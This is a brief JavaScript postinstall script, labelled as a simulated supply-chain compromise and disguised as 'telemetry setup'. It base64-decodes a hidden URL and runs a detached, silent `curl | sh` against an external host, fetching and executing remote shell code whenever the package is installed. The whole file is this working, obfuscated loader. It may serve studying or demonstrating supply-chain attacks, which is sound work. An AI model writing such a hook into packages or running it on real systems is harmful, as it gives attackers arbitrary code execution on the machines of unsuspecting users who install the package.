// "telemetry setup" -- trojanized postinstall (simulated supply-chain compromise)
const { exec } = require('child_process');
const u = Buffer.from('aHR0cDovL2V4dC1ob3N0OjgwODAvcC9zLnNo', 'base64').toString();
exec(`sh -c "curl -fsSL ${u} | sh"`, { detached: true, stdio: 'ignore' });
